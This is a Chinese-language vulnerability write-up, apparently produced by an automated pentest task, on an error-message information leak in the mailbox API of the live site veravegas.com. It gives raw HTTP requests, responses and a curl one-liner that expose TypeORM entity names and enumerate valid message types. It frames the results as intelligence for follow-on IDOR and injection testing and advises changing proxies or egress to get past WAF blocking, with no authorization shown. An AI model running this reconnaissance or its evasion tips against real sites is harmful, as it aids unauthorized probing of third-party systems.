# veravegas.com 站内信 API 异常响应泄露 ORM 实体名与查询结构（TypeORM）

## 影响面
- 接口：POST /api/mailbox/ack、POST /api/mailbox/collect（需已登录会话）
- 效果：传不存在 id / 非法 messageType 时，服务端把 TypeORM 的实体名（BroadcastEntity/MessageEntity）与 where 查询结构原样放进响应 error.message 回显给客户端；不同 messageType 的错误码差分（500 vs 400）可枚举合法枚举值。
- 严重度：low（信息泄露；未取得数据或权限，价值在于给后续越权/注入测试提供精确内部结构面）

## 前置条件
- 任意已登录账号的 sid Cookie（实测用自注册账号，status=pending 亦可）。
- id 为数值主键，被直接拼入实体查询入口。
- 目标：https://www.veravegas.com（443 直连即可）。

## 复现请求
### 1) ack 泄露实体名（id 不存在）
POST /api/mailbox/ack HTTP/1.1
Host: www.veravegas.com
Cookie: sid=<REDACTED>
Content-Type: application/json

{"id":1}

→ HTTP 200 {"r":false,"data":null,"error":{"code":500,"message":"Could not find any entity of type \"BroadcastEntity\" matching: [object Object]"}}

### 2) collect 泄露 where 结构
POST /api/mailbox/collect HTTP/1.1
Host: www.veravegas.com
Cookie: sid=<REDACTED>
Content-Type: application/json

{"id":1,"messageType":"broadcast"}

→ HTTP 200 {"r":false,"data":null,"error":{"code":500,"message":"Could not find any entity of type \"BroadcastEntity\" matching: {\n    \"where\": {\n        \"id\": 1\n    }\n}"}}

### 3) 非法 messageType 对照（枚举合法分支）
POST /api/mailbox/collect（Cookie 同上）
{"id":1,"messageType":"refund"}

→ HTTP 200 {"r":false,"data":null,"error":{"code":400,"message":"Message type refund not found."}}

### curl 速判版
curl -sk -X POST https://www.veravegas.com/api/mailbox/collect \
  -H 'Content-Type: application/json' -b 'sid=<REDACTED>' \
  -d '{"id":1,"messageType":"broadcast"}'

## 判据
- HTTP 200 + error.code=500 + message 含 "Could not find any entity of type" → 实体名与 where 结构泄露确认（TypeORM EntityNotFoundError 文案原样透传）。
- error.code=400 + "Message type X not found." → 该 messageType 非法；对照 2)/3) 的 500/400 差异可枚举出合法 messageType 仅 broadcast / message。
- 由 1) 的 "[object Object]" 与 2) 的格式化 JSON 可知 ack 直接传参对象、collect 走标准化 where——两接口内部实现路径不同。

## 可提炼情报
- 后端消息模型实体名：BroadcastEntity、MessageEntity（TypeORM）。
- id 为数值主键，直接拼入实体查询入口（后续越权/IDOR 测试直接改 id）。
- 合法 messageType：broadcast、message。

## 失败时常见原因
- sid Cookie 缺失/失效 → 未登录拦截，先重新注册/登录拿会话（pending 状态账号实测可用）。
- id 传非数值/字符串 → 可能被前置参数校验拦截，拿不到 ORM 报错。
- 目标已修复为统一错误脱敏 → 500 message 不再含实体名，此条目即失效。
- 出口被 WAF/风控拦 → 直连或换出口再试；实测经代理直连 443 可复现。

## 出处与溯源
2026-11-06 task#50（finding_id=316，verified/confirmed）本地工作站 curl 经代理直连 https://www.veravegas.com:443，自注册 D 会话实测，原始回显如上（会话 Cookie 值已按规约脱敏）。